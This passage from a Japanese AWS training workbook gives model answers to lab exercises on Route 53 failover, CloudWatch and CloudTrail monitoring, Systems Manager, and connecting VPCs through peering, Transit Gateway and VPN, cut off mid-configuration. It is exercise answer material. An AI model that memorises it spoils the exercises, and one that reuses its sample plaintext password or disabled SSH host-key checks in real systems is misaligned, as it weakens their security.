 {"Action": "CREATE", "ResourceRecordSet": {"Name": "www.minato-shop.jp", "Type": "A", "SetIdentifier": "secondary", "Failover": "SECONDARY", "TTL": 60, "ResourceRecords": [{"Value": "$SORRY"}]}},
 {"Action": "CREATE", "ResourceRecordSet": {"Name": "minato-shop.jp", "Type": "A", "AliasTarget": {"HostedZoneId": "$(basename $ZID)", "DNSName": "www.minato-shop.jp", "EvaluateTargetHealth": true}}},
 {"Action": "CREATE", "ResourceRecordSet": {"Name": "minato-shop.jp", "Type": "MX", "TTL": 3600, "ResourceRecords": [{"Value": "10 mail.minato-shop.jp"}]}},
 {"Action": "CREATE", "ResourceRecordSet": {"Name": "minato-shop.jp", "Type": "TXT", "TTL": 3600, "ResourceRecords": [{"Value": "\"v=spf1 -all\""}]}}
]}
EOF
aws route53 change-resource-record-sets --hosted-zone-id $ZID --change-batch file://www.json --query ChangeInfo.Status --output text
aws route53 list-resource-record-sets --hosted-zone-id $ZID --query 'ResourceRecordSets[].[Name,Type,SetIdentifier]' --output text
```

2. dig と curl で確かめる。頂点の CNAME は作れない

ADMIN：

```
dig +short www.minato-shop.jp
dig +short minato-shop.jp
dig +short MX minato-shop.jp
dig +short TXT minato-shop.jp
curl -s http://www.minato-shop.jp/
aws route53 change-resource-record-sets --hosted-zone-id $ZID --change-batch '{"Changes":[{"Action":"CREATE","ResourceRecordSet":{"Name":"minato-shop.jp","Type":"CNAME","TTL":300,"ResourceRecords":[{"Value":"x.example.com"}]}}]}'; echo rc=$?
```

3. web-asg を 0 台にして sorry に切り替わるのを確かめ、戻す

ADMIN：

```
aws autoscaling update-auto-scaling-group --auto-scaling-group-name web-asg --min-size 0 --desired-capacity 0
aws route53 get-health-check-status --health-check-id $HC --query 'HealthCheckObservations[0].StatusReport.Status' --output text
dig +short www.minato-shop.jp
curl -s http://www.minato-shop.jp/
aws autoscaling update-auto-scaling-group --auto-scaling-group-name web-asg --min-size 2 --desired-capacity 2
dig +short www.minato-shop.jp
```

4. プライベートホストゾーン minato.internal（minato-vpc）と bastion・web のレコード

ADMIN：

```
VPC=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=minato-vpc --query 'Vpcs[0].VpcId' --output text)
PZ=$(aws route53 create-hosted-zone --name minato.internal --caller-reference pz-1 --hosted-zone-config PrivateZone=true --vpc VPCRegion=ap-northeast-1,VPCId=$VPC --query HostedZone.Id --output text)
BIP=$(aws ec2 describe-instances --filters Name=tag:Name,Values=bastion Name=instance-state-name,Values=running --query 'Reservations[0].Instances[0].PrivateIpAddress' --output text)
aws route53 change-resource-record-sets --hosted-zone-id $PZ --change-batch "{\"Changes\":[{\"Action\":\"CREATE\",\"ResourceRecordSet\":{\"Name\":\"bastion.minato.internal\",\"Type\":\"A\",\"TTL\":300,\"ResourceRecords\":[{\"Value\":\"$BIP\"}]}},{\"Action\":\"CREATE\",\"ResourceRecordSet\":{\"Name\":\"web.minato.internal\",\"Type\":\"CNAME\",\"TTL\":300,\"ResourceRecords\":[{\"Value\":\"$ALB\"}]}}]}" --query ChangeInfo.Status --output text
dig +short bastion.minato.internal; echo rc=$?
```

bastion：

```
dnf install -y bind-utils >/dev/null 2>&1
dig +short bastion.minato.internal
dig +short web.minato.internal
dig nothere.minato.internal | grep status
dig +short www.minato-shop.jp
```

<!--SEC a144-->
## 解答例 お題 144 CloudWatch・CloudTrail・VPC フローログ

SNS で通知を受け、アラーム・CloudWatch エージェント・メトリクスフィルター・VPC フローログ・CloudTrail の証跡を作る例です。メールはコンソールの SNS ›「メールの受信トレイ」で見て、確認のリンクを開きます。

1. SNS トピック ops-alerts とメールの購読（受信トレイで確認のリンクを開く）

ADMIN：

```
TOPIC=$(aws sns create-topic --name ops-alerts --query TopicArn --output text); echo $TOPIC
aws sns subscribe --topic-arn $TOPIC --protocol email --notification-endpoint ops@minato-shop.jp
aws sns list-subscriptions-by-topic --topic-arn $TOPIC --query 'Subscriptions[].SubscriptionArn' --output text
aws sns list-subscriptions --query 'Subscriptions[0].SubscriptionArn' --output text
aws sns publish --topic-arn $TOPIC --subject test --message 'hello from ADMIN' --query MessageId --output text
```

2. アラーム web1-cpu-high（CPUUtilization > 70、1 分 × 2 回）

ADMIN：

```
W1=$(aws ec2 describe-instances --filters Name=tag:Name,Values=web1 Name=instance-state-name,Values=running --query 'Reservations[0].Instances[0].InstanceId' --output text)
aws cloudwatch put-metric-alarm --alarm-name web1-cpu-high --alarm-description 'web1 CPU > 70%' --metric-name CPUUtilization --namespace AWS/EC2 --statistic Average --period 60 --evaluation-periods 2 --datapoints-to-alarm 2 --threshold 70 --comparison-operator GreaterThanThreshold --dimensions Name=InstanceId,Value=$W1 --alarm-actions $TOPIC --ok-actions $TOPIC
aws cloudwatch describe-alarms --alarm-names web1-cpu-high --query 'MetricAlarms[0].[StateValue,StateReason]' --output text
aws cloudwatch describe-alarms --alarm-names web1-cpu-high --query 'MetricAlarms[0].StateValue' --output text
```

3. web1 に負荷をかけて ALARM とメールを確かめ、止めて OK に戻る。set-alarm-state で通知だけ試す

web1：

```
dnf install -y stress-ng >/dev/null 2>&1
stress-ng --cpu 2 --timeout 300 &
```

ADMIN：

```
aws cloudwatch describe-alarms --alarm-names web1-cpu-high --query 'MetricAlarms[0].StateValue' --output text
aws cloudwatch describe-alarms --alarm-names web1-cpu-high --query 'MetricAlarms[0].[StateValue,StateReason]' --output text
aws cloudwatch describe-alarm-history --alarm-name web1-cpu-high --history-item-type Action --query 'AlarmHistoryItems[0].HistorySummary' --output text
```

web1：

```
pkill stress-ng; sleep 1; echo done
```

ADMIN：

```
aws cloudwatch set-alarm-state --alarm-name web1-cpu-high --state-value ALARM --state-reason 'test notification'
aws cloudwatch describe-alarms --alarm-names web1-cpu-high --query 'MetricAlarms[0].StateValue' --output text
```

4. エージェントの設定をパラメータストアに置き、web-role に CloudWatchAgentServerPolicy

ADMIN：

```
cat > cwagent.json <<'EOF'
{
  "agent": {
    "run_as_user": "root"
  },
  "logs": {
    "logs_collected": {
      "files": {
        "collect_list": [
          {
            "file_path": "/var/log/httpd/access_log",
            "log_group_name": "/minato/web/httpd/access",
            "log_stream_name": "{instance_id}",
            "retention_in_days": 30
          },
          {
            "file_path": "/var/log/httpd/error_log",
            "log_group_name": "/minato/web/httpd/error",
            "log_stream_name": "{instance_id}",
            "retention_in_days": 30
          }
        ]
      }
    }
  },
  "metrics": {
    "namespace": "CWAgent",
    "append_dimensions": {
      "InstanceId": "${aws:InstanceId}"
    },
    "metrics_collected": {
      "mem": {
        "measurement": [
          "mem_used_percent"
        ]
      }
    }
  }
}
EOF
aws ssm put-parameter --name AmazonCloudWatch-web --type String --value file://cwagent.json
aws iam attach-role-policy --role-name web-role --policy-arn arn:aws:iam::aws:policy/CloudWatchAgentServerPolicy
aws iam list-attached-role-policies --role-name web-role --query 'AttachedPolicies[].PolicyName' --output text
```

5. web1 にエージェントを入れて設定を読む（web2 も同じ）

web1：

```
dnf install -y amazon-cloudwatch-agent >/dev/null 2>&1; echo rc=$?
/opt/aws/amazon-cloudwatch-agent/bin/amazon-cloudwatch-agent-ctl -a fetch-config -m ec2 -s -c ssm:AmazonCloudWatch-web
/opt/aws/amazon-cloudwatch-agent/bin/amazon-cloudwatch-agent-ctl -a status
systemctl is-active amazon-cloudwatch-agent
```

6. アクセスログとメモリのメトリクスが届くのを確かめる

bastion：

```
curl -s -o /dev/null -w '%{http_code}\n' http://＜web1 の IP＞/
curl -s -o /dev/null -w '%{http_code}\n' http://＜web1 の IP＞/admin.php
```

ADMIN：

```
aws logs describe-log-groups --log-group-name-prefix /minato/web --query 'logGroups[].[logGroupName,retentionInDays]' --output text
aws logs tail /minato/web/httpd/access --since 10m
aws logs filter-log-events --log-group-name /minato/web/httpd/access --filter-pattern '[ip, id, user, timestamp, request, status_code=404, size]' --query 'events[].message' --output text
aws cloudwatch list-metrics --namespace CWAgent --query 'Metrics[].[MetricName,Dimensions[0].Value]' --output text
```

7. メトリクスフィルター http-404 とアラーム web-404

ADMIN：

```
aws logs put-metric-filter --log-group-name /minato/web/httpd/access --filter-name http-404 --filter-pattern '[ip, id, user, timestamp, request, status_code=404, size]' --metric-transformations metricName=NotFoundCount,metricNamespace=Minato/Web,metricValue=1,defaultValue=0
aws cloudwatch put-metric-alarm --alarm-name web-404 --metric-name NotFoundCount --namespace Minato/Web --statistic Sum --period 300 --evaluation-periods 1 --threshold 1 --comparison-operator GreaterThanOrEqualToThreshold --treat-missing-data notBreaching --alarm-actions $TOPIC
aws logs describe-metric-filters --log-group-name /minato/web/httpd/access --query 'metricFilters[0].[filterName,metricTransformations[0].metricName]' --output text
aws cloudwatch describe-alarms --alarm-names web-404 --query 'MetricAlarms[0].StateValue' --output text
```

bastion：

```
curl -s -o /dev/null http://＜web1 の IP＞/wp-login.php
```

ADMIN：

```
aws cloudwatch describe-alarms --alarm-names web-404 --query 'MetricAlarms[0].StateValue' --output text
```

8. VPC フローログ（/minato/vpc/flowlogs）と Logs Insights で REJECT を調べる

ADMIN：

```
VPC=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=minato-vpc --query 'Vpcs[0].VpcId' --output text)
aws iam create-role --role-name vpc-flowlogs-role --assume-role-policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"Service":"vpc-flow-logs.amazonaws.com"},"Action":"sts:AssumeRole"}]}' --query Role.Arn --output text
aws iam put-role-policy --role-name vpc-flowlogs-role --policy-name flowlogs-to-cwl --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":["logs:CreateLogGroup","logs:CreateLogStream","logs:PutLogEvents","logs:DescribeLogGroups","logs:DescribeLogStreams"],"Resource":"*"}]}'
aws ec2 create-flow-logs --resource-type VPC --resource-ids $VPC --traffic-type ALL --log-group-name /minato/vpc/flowlogs --deliver-logs-permission-arn arn:aws:iam::123456789012:role/vpc-flowlogs-role --max-aggregation-interval 60
aws ec2 describe-flow-logs --query 'FlowLogs[0].[FlowLogStatus,DeliverLogsStatus,LogGroupName,TrafficType]' --output text
BIP=$(aws ec2 describe-addresses --filters Name=tag:Name,Values=bastion-eip --query 'Addresses[0].PublicIp' --output text)
curl -s -m 3 http://$BIP/; echo rc=$?
ssh -i minato-key.pem -o StrictHostKeyChecking=no -o ConnectTimeout=3 ec2-user@$BIP hostname
aws logs describe-log-streams --log-group-name /minato/vpc/flowlogs --query 'logStreams[].logStreamName' --output text
aws logs filter-log-events --log-group-name /minato/vpc/flowlogs --filter-pattern '[version, account, eni, src=198.51.100.2, dst, srcport, dstport=80, protocol, packets, bytes, start, end, action=REJECT, status]' --query 'events[0].message' --output text
QID=$(aws logs start-query --log-group-name /minato/vpc/flowlogs --start-time $(($(date +%s)-900)) --end-time $(date +%s) --query-string 'filter action="REJECT" | stats count(*) as n by srcAddr, dstPort | sort n desc' --query queryId --output text)
aws logs get-query-results --query-id $QID --output json
aws logs filter-log-events --log-group-name /minato/vpc/flowlogs --filter-pattern '[v, a, eni, src=198.51.100.2, dst, sp, dp=22, pr, pk, by, st, en, action=ACCEPT, s]' --query 'length(events)' --output text
```

9. CloudTrail の証跡 minato-trail（S3 と CloudWatch Logs）。バケットポリシーが要る

ADMIN：

```
aws s3 mb s3://minato-trail-123456789012
aws cloudtrail create-trail --name minato-trail --s3-bucket-name minato-trail-123456789012; echo rc=$?
cat > trail-bucket.json <<'EOF'
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "AWSCloudTrailAclCheck",
      "Effect": "Allow",
      "Principal": {
        "Service": "cloudtrail.amazonaws.com"
      },
      "Action": "s3:GetBucketAcl",
      "Resource": "arn:aws:s3:::minato-trail-123456789012"
    },
    {
      "Sid": "AWSCloudTrailWrite",
      "Effect": "Allow",
      "Principal": {
        "Service": "cloudtrail.amazonaws.com"
      },
      "Action": "s3:PutObject",
      "Resource": "arn:aws:s3:::minato-trail-123456789012/AWSLogs/123456789012/*",
      "Condition": {
        "StringEquals": {
          "s3:x-amz-acl": "bucket-owner-full-control"
        }
      }
    }
  ]
}
EOF
aws s3api put-bucket-policy --bucket minato-trail-123456789012 --policy file://trail-bucket.json
aws logs create-log-group --log-group-name /minato/cloudtrail
aws iam create-role --role-name cloudtrail-cwl-role --assume-role-policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"Service":"cloudtrail.amazonaws.com"},"Action":"sts:AssumeRole"}]}' --query Role.Arn --output text
aws iam put-role-policy --role-name cloudtrail-cwl-role --policy-name to-cwl --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":["logs:CreateLogStream","logs:PutLogEvents"],"Resource":"arn:aws:logs:ap-northeast-1:123456789012:log-group:/minato/cloudtrail:*"}]}'
aws cloudtrail create-trail --name minato-trail --s3-bucket-name minato-trail-123456789012 --is-multi-region-trail --enable-log-file-validation --cloud-watch-logs-log-group-arn 'arn:aws:logs:ap-northeast-1:123456789012:log-group:/minato/cloudtrail:*' --cloud-watch-logs-role-arn arn:aws:iam::123456789012:role/cloudtrail-cwl-role --query TrailARN --output text
aws cloudtrail start-logging --name minato-trail
aws logs put-metric-filter --log-group-name /minato/cloudtrail --filter-name sg-changes --filter-pattern '{ ($.eventName = AuthorizeSecurityGroupIngress) || ($.eventName = RevokeSecurityGroupIngress) || ($.eventName = CreateSecurityGroup) || ($.eventName = DeleteSecurityGroup) }' --metric-transformations metricName=SecurityGroupChanges,metricNamespace=Minato/Security,metricValue=1
aws cloudwatch put-metric-alarm --alarm-name sg-changed --metric-name SecurityGroupChanges --namespace Minato/Security --statistic Sum --period 300 --evaluation-periods 1 --threshold 1 --comparison-operator GreaterThanOrEqualToThreshold --treat-missing-data notBreaching --alarm-actions $TOPIC
aws cloudtrail get-trail-status --name minato-trail --query IsLogging --output text
```

10. SG の変更を検知するアラーム sg-changed を確かめ、S3 の証跡ファイルも読む

ADMIN：

```
SG=$(aws ec2 describe-security-groups --filters Name=group-name,Values=web-sg --query 'SecurityGroups[0].GroupId' --output text)
aws ec2 authorize-security-group-ingress --group-id $SG --protocol tcp --port 8080 --cidr 10.139.0.0/16 --query Return --output text
aws logs filter-log-events --log-group-name /minato/cloudtrail --filter-pattern '{ $.eventName = "AuthorizeSecurityGroupIngress" }' --query 'events[0].message' --output text | jq -r '.userIdentity.arn, .sourceIPAddress, .eventSource'
aws cloudwatch describe-alarms --alarm-names sg-changed --query 'MetricAlarms[0].StateValue' --output text
KEY=$(aws s3api list-objects-v2 --bucket minato-trail-123456789012 --prefix AWSLogs/123456789012/CloudTrail/ --query 'Contents[-1].Key' --output text); echo $KEY
aws s3 cp s3://minato-trail-123456789012/$KEY ./trail.json.gz
zcat trail.json.gz | jq -r '.Records[] | select(.eventName=="AuthorizeSecurityGroupIngress") | .requestID != null, .userIdentity.userName'
aws cloudtrail get-trail-status --name minato-trail --query '[IsLogging,LatestDeliveryError]' --output text
```

<!--SEC a145-->
## 解答例 お題 145 Systems Manager

SSH を使わずに Systems Manager でノードを管理する例です。インスタンス ID は変数（$W1 など）で扱います。

1. マネージドノードの一覧（web1・web2 だけ）。bastion にロール bastion-ssm-role を付けてオンラインにする

ADMIN：

```
BASTION=$(aws ec2 describe-instances --filters Name=tag:Name,Values=bastion Name=instance-state-name,Values=running --query 'Reservations[0].Instances[0].InstanceId' --output text)
aws ssm describe-instance-information --query 'InstanceInformationList[].InstanceId' --output text
aws iam create-role --role-name bastion-ssm-role --assume-role-policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"Service":"ec2.amazonaws.com"},"Action":"sts:AssumeRole"}]}' --query Role.RoleName --output text
aws iam attach-role-policy --role-name bastion-ssm-role --policy-arn arn:aws:iam::aws:policy/AmazonSSMManagedInstanceCore
aws iam create-instance-profile --instance-profile-name bastion-ssm-role --query InstanceProfile.InstanceProfileName --output text
aws iam add-role-to-instance-profile --instance-profile-name bastion-ssm-role --role-name bastion-ssm-role
aws ec2 associate-iam-instance-profile --instance-id $BASTION --iam-instance-profile Name=bastion-ssm-role --query IamInstanceProfileAssociation.State --output text
aws ssm describe-instance-information --filters Key=InstanceIds,Values=$BASTION --query 'InstanceInformationList[0].PingStatus' --output text
```

bastion：

```
sudo tail -3 /var/log/amazon/ssm/amazon-ssm-agent.log
```

2. ADMIN に session-manager-plugin を入れて、セッションマネージャーで web1 に入る（ssm-user・sudo）

ADMIN：

```
W1=$(aws ec2 describe-instances --filters Name=tag:Name,Values=web1 Name=instance-state-name,Values=running --query 'Reservations[0].Instances[0].InstanceId' --output text)
aws ssm start-session --target $W1; echo rc=$?
dnf install -y https://s3.amazonaws.com/session-manager-downloads/plugin/latest/linux_64bit/session-manager-plugin.rpm >/dev/null 2>&1; echo rc=$?
session-manager-plugin
aws ssm start-session --target $W1
```

web1（セッションマネージャーの中）：

```
whoami
pwd
sudo -i
hostname
exit
exit
```

ADMIN：

```
hostname
aws ssm describe-sessions --state History --query 'Sessions[0].[Target,Status]' --output text
```

3. Run Command（AWS-RunShellScript）を web1・web2 へ、出力は S3 バケット minato-ssm-out-123456789012

ADMIN：

```
BATCH1=$(aws ec2 describe-instances --filters Name=tag:Name,Values=batch1 Name=instance-state-name,Values=running --query 'Reservations[0].Instances[0].InstanceId' --output text)
aws s3 mb s3://minato-ssm-out-123456789012
aws iam put-role-policy --role-name web-role --policy-name ssm-output --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"s3:PutObject","Resource":"arn:aws:s3:::minato-ssm-out-123456789012/*"}]}'
CID=$(aws ssm send-command --document-name AWS-RunShellScript --targets Key=tag:Name,Values=web1,web2 --parameters 'commands=["hostname","systemctl is-active httpd","curl -s localhost/"]' --output-s3-bucket-name minato-ssm-out-123456789012 --output-s3-key-prefix runcmd --comment 'check httpd' --query Command.CommandId --output text); echo $CID
aws ssm list-command-invocations --command-id $CID --details --query 'CommandInvocations[].[InstanceId,Status,CommandPlugins[0].ResponseCode]' --output text
aws ssm get-command-invocation --command-id $CID --instance-id $W1 --query StandardOutputContent --output text
aws s3 ls s3://minato-ssm-out-123456789012/runcmd/$CID/ --recursive
CID2=$(aws ssm send-command --document-name AWS-RunShellScript --instance-ids $W1 --parameters commands='ls /nothere' --query Command.CommandId --output text)
aws ssm get-command-invocation --command-id $CID2 --instance-id $W1 --query '[Status,ResponseCode,StandardErrorContent]' --output text
aws ssm send-command --document-name AWS-RunShellScript --instance-ids $BATCH1 --parameters commands=hostname; echo rc=$?
```

4. パラメータストア：/minato/web/message（String）と /minato/db/password（SecureString）を web1 から読む

ADMIN：

```
aws ssm put-parameter --name /minato/web/message --type String --value 'welcome to minato'
aws ssm put-parameter --name /minato/db/password --type SecureString --value 'S3cret!2026'
aws ssm put-parameter --name /minato/web/message --type String --value 'hello'; echo rc=$?
aws ssm put-parameter --name /minato/web/message --value 'hello again' --overwrite --query Version --output text
aws ssm get-parameters-by-path --path /minato --recursive --query 'Parameters[].[Name,Type,Version]' --output text
```

web1：

```
aws ssm get-parameter --name /minato/web/message --query Parameter.Value --output text
aws ssm get-parameter --name /minato/db/password --query Parameter.Value --output text
aws ssm get-parameter --name /minato/db/password --with-decryption --query Parameter.Value --output text
```

5. isolated-a の batch1：インターフェイス型エンドポイント ssm・ssmmessages・ec2messages と vpce-sg（443 を VPC から）

ADMIN：

```
VPC=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=minato-vpc --query 'Vpcs[0].VpcId' --output text)
ISO=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=isolated-a --query 'Subnets[0].SubnetId' --output text)
ESG=$(aws ec2 create-security-group --group-name vpce-sg --description 'interface endpoints' --vpc-id $VPC --query GroupId --output text)
for s in ssm ssmmessages ec2messages; do aws ec2 create-vpc-endpoint --vpc-id $VPC --vpc-endpoint-type Interface --service-name com.amazonaws.ap-northeast-1.$s --subnet-ids $ISO --security-group-ids $ESG --private-dns-enabled --query VpcEndpoint.VpcEndpointId --output text; done
aws ssm describe-instance-information --filters Key=InstanceIds,Values=$BATCH1 --query 'InstanceInformationList[0].PingStatus' --output text
```

batch1：

```
getent hosts ssm.ap-northeast-1.amazonaws.com
curl -s -m 3 -o /dev/null -w '%{http_code}\n' https://ssm.ap-northeast-1.amazonaws.com/; echo rc=$?
```

ADMIN：

```
aws ec2 authorize-security-group-ingress --group-id $ESG --protocol tcp --port 443 --cidr 10.139.0.0/16 --query Return --output text
aws ssm describe-instance-information --filters Key=InstanceIds,Values=$BATCH1 --query 'InstanceInformationList[0].PingStatus' --output text
```

batch1：

```
curl -s -o /dev/null -w '%{http_code}\n' https://ssm.ap-northeast-1.amazonaws.com/
curl -s -m 3 https://www.example.com/ >/dev/null; echo rc=$?
```

6. Patch Manager：Scan → 欠けているパッチ → Install（RebootIfNeeded）

ADMIN：

```
W2=$(aws ec2 describe-instances --filters Name=tag:Name,Values=web2 Name=instance-state-name,Values=running --query 'Reservations[0].Instances[0].InstanceId' --output text)
CID3=$(aws ssm send-command --document-name AWS-RunPatchBaseline --targets Key=tag:Name,Values=web1,web2 --parameters Operation=Scan --query Command.CommandId --output text)
aws ssm describe-instance-patch-states --instance-ids $W1 $W2 --query 'InstancePatchStates[].[InstanceId,Operation,MissingCount,InstalledCount,NotApplicableCount]' --output text
aws ssm describe-instance-patches --instance-id $W1 --filters Key=State,Values=Missing --query 'Patches[].[KBId,Severity]' --output text
```

web1：

```
dnf check-update --security; echo rc=$?
uname -r
```

ADMIN：

```
CID4=$(aws ssm send-command --document-name AWS-RunPatchBaseline --instance-ids $W1 --parameters Operation=Install,RebootOption=RebootIfNeeded --query Command.CommandId --output text)
aws ssm get-command-invocation --command-id $CID4 --instance-id $W1 --query StandardOutputContent --output text | tail -3
aws ssm send-command --document-name AWS-RunPatchBaseline --instance-ids $W1 --parameters Operation=Scan --query Command.Status --output text
aws ssm describe-instance-patch-states --instance-ids $W1 --query 'InstancePatchStates[0].[Operation,MissingCount,InstalledCount,InstalledPendingRebootCount]' --output text
```

web1：

```
uname -r
rpm -q curl
```

<!--SEC a146-->
## 解答例 お題 146 VPC 間と社内をつなぐ

minato-vpc・dev-vpc・shared-vpc と社内（R1・DNS1・ADMIN）を、ピアリング・Transit Gateway・Site-to-Site VPN・Direct Connect・Route 53 Resolver でつなぐ例です。R1 の VPN の設定は、AWS が出すサンプル設定（get-vpn-connection-device-sample-configuration）の値（事前共有鍵・トンネルの IP）を使います。DNS1 の forwarders は、インバウンドエンドポイントの 2 つの IP（list-resolver-endpoint-ip-addresses の出力）です。

1. ID を変数に入れる

ADMIN：

```
MV=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=minato-vpc --query 'Vpcs[0].VpcId' --output text)
DV=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=dev-vpc --query 'Vpcs[0].VpcId' --output text)
SV=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=shared-vpc --query 'Vpcs[0].VpcId' --output text)
WSG=$(aws ec2 describe-security-groups --filters Name=group-name,Values=web-sg --query 'SecurityGroups[0].GroupId' --output text)
SSG=$(aws ec2 describe-security-groups --filters Name=group-name,Values=shared-sg --query 'SecurityGroups[0].GroupId' --output text)
ACL=$(aws ec2 describe-network-acls --filters Name=tag:Name,Values=private-acl --query 'NetworkAcls[0].NetworkAclId' --output text)
PRT=$(aws ec2 describe-route-tables --filters Name=vpc-id,Values=$MV Name=tag:Name,Values=private-rt-a,private-rt-c --query 'RouteTables[].RouteTableId' --output text)
```

2. ピアリング minato-vpc ↔ dev-vpc：作成・承認・両側のルート・web-sg・private-acl のルール 120

ADMIN：

```
PCX=$(aws ec2 create-vpc-peering-connection --vpc-id $MV --peer-vpc-id $DV --tag-specifications 'ResourceType=vpc-peering-connection,Tags=[{Key=Name,Value=minato-dev}]' --query VpcPeeringConnection.VpcPeeringConnectionId --output text); echo $PCX
aws ec2 describe-vpc-peering-connections --vpc-peering-connection-ids $PCX --query 'VpcPeeringConnections[0].Status.Code' --output text
aws ec2 accept-vpc-peering-connection --vpc-peering-connection-id $PCX --query VpcPeeringConnection.Status.Code --output text
for r in $PRT; do aws ec2 create-route --route-table-id $r --destination-cidr-block 10.146.0.0/16 --vpc-peering-connection-id $PCX --query Return --output text; done
```

dev1：

```
curl -s -m 3 http://10.139.11.10/; echo rc=$?
```

ADMIN：

```
DRT=$(aws ec2 describe-route-tables --filters Name=tag:Name,Values=dev-rt --query 'RouteTables[0].RouteTableId' --output text)
aws ec2 create-route --route-table-id $DRT --destination-cidr-block 10.139.0.0/16 --vpc-peering-connection-id $PCX --query Return --output text
aws ec2 authorize-security-group-ingress --group-id $WSG --protocol tcp --port 80 --cidr 10.146.0.0/16 --query Return --output text
```

dev1：

```
curl -s -m 3 http://10.139.11.10/; echo rc=$?
```

ADMIN：

```
aws ec2 create-network-acl-entry --network-acl-id $ACL --ingress --rule-number 120 --protocol -1 --cidr-block 10.146.0.0/16 --rule-action allow
```

dev1：

```
curl -s -m 3 http://10.139.11.10/; echo rc=$?
curl -s -m 3 https://www.example.com/ >/dev/null; echo rc=$?
```

3. Transit Gateway minato-tgw：アタッチメント 2 つ、ルートテーブル rt-prod・rt-shared（関連付けと伝播）、VPC のルート

ADMIN：

```
TGW=$(aws ec2 create-transit-gateway --description minato --options AmazonSideAsn=64512,DefaultRouteTableAssociation=disable,DefaultRouteTablePropagation=disable --tag-specifications 'ResourceType=transit-gateway,Tags=[{Key=Name,Value=minato-tgw}]' --query TransitGateway.TransitGatewayId --output text); echo $TGW
RA=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=private-a --query 'Subnets[0].SubnetId' --output text); RC=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=private-c --query 'Subnets[0].SubnetId' --output text)
SA=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=shared-a --query 'Subnets[0].SubnetId' --output text); SC=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=shared-c --query 'Subnets[0].SubnetId' --output text)
MATT=$(aws ec2 create-transit-gateway-vpc-attachment --transit-gateway-id $TGW --vpc-id $MV --subnet-ids $RA $RC --query TransitGatewayVpcAttachment.TransitGatewayAttachmentId --output text)
SATT=$(aws ec2 create-transit-gateway-vpc-attachment --transit-gateway-id $TGW --vpc-id $SV --subnet-ids $SA $SC --query TransitGatewayVpcAttachment.TransitGatewayAttachmentId --output text)
RTP=$(aws ec2 create-transit-gateway-route-table --transit-gateway-id $TGW --tag-specifications 'ResourceType=transit-gateway-route-table,Tags=[{Key=Name,Value=rt-prod}]' --query TransitGatewayRouteTable.TransitGatewayRouteTableId --output text)
RTS=$(aws ec2 create-transit-gateway-route-table --transit-gateway-id $TGW --tag-specifications 'ResourceType=transit-gateway-route-table,Tags=[{Key=Name,Value=rt-shared}]' --query TransitGatewayRouteTable.TransitGatewayRouteTableId --output text)
aws ec2 associate-transit-gateway-route-table --transit-gateway-route-table-id $RTP --transit-gateway-attachment-id $MATT --query Association.State --output text
aws ec2 associate-transit-gateway-route-table --transit-gateway-route-table-id $RTS --transit-gateway-attachment-id $SATT --query Association.State --output text
aws ec2 enable-transit-gateway-route-table-propagation --transit-gateway-route-table-id $RTP --transit-gateway-attachment-id $SATT --query Propagation.State --output text
aws ec2 enable-transit-gateway-route-table-propagation --transit-gateway-route-table-id $RTS --transit-gateway-attachment-id $MATT --query Propagation.State --output text
aws ec2 enable-transit-gateway-route-table-propagation --transit-gateway-route-table-id $RTS --transit-gateway-attachment-id $SATT --query Propagation.State --output text
for r in $PRT; do aws ec2 create-route --route-table-id $r --destination-cidr-block 10.200.0.0/16 --transit-gateway-id $TGW --query Return --output text; done
SRT=$(aws ec2 describe-route-tables --filters Name=tag:Name,Values=shared-rt --query 'RouteTables[0].RouteTableId' --output text)
aws ec2 create-route --route-table-id $SRT --destination-cidr-block 10.139.0.0/16 --transit-gateway-id $TGW --query Return --output text
aws ec2 authorize-security-group-ingress --group-id $SSG --protocol tcp --port 80 --cidr 10.139.0.0/16 --query Return --output text
aws ec2 search-transit-gateway-routes --transit-gateway-route-table-id $RTP --filters Name=type,Values=propagated --query 'Routes[].[DestinationCidrBlock,State]' --output text
```

web1：

```
curl -s -m 3 http://10.200.1.10/; echo rc=$?
```

dev1：

```
curl -s -m 3 http://10.200.1.10/; echo rc=$?
```

4. Site-to-Site VPN（CGW 198.51.100.2・AS 65000）を TGW に。サンプル設定を R1 に入れて BGP

ADMIN：

```
CGW=$(aws ec2 create-customer-gateway --type ipsec.1 --public-ip 198.51.100.2 --bgp-asn 65000 --tag-specifications 'ResourceType=customer-gateway,Tags=[{Key=Name,Value=minato-r1}]' --query CustomerGateway.CustomerGatewayId --output text); echo $CGW
VPN=$(aws ec2 create-vpn-connection --type ipsec.1 --customer-gateway-id $CGW --transit-gateway-id $TGW --options StaticRoutesOnly=false --query VpnConnection.VpnConnectionId --output text); echo $VPN
VATT=$(aws ec2 describe-transit-gateway-attachments --filters Name=resource-id,Values=$VPN --query 'TransitGatewayAttachments[0].TransitGatewayAttachmentId' --output text); echo $VATT
aws ec2 associate-transit-gateway-route-table --transit-gateway-route-table-id $RTS --transit-gateway-attachment-id $VATT --query Association.State --output text
aws ec2 enable-transit-gateway-route-table-propagation --transit-gateway-route-table-id $RTP --transit-gateway-attachment-id $VATT --query Propagation.State --output text
aws ec2 enable-transit-gateway-route-table-propagation --transit-gateway-route-table-id $RTS --transit-gateway-attachment-id $VATT --query Propagation.State --output text
aws ec2 get-vpn-connection-device-sample-configuration --vpn-connection-id $VPN --vpn-connection-device-type-id 7125681a --output text > r1-vpn.txt; grep -c neighbor r1-vpn.txt
aws ec2 describe-vpn-connections --vpn-connection-ids $VPN --query 'VpnConnections[0].VgwTelemetry[].Status' --output text
```

R1：

```
enable
configure terminal
crypto isakmp policy 200
 encryption aes 128
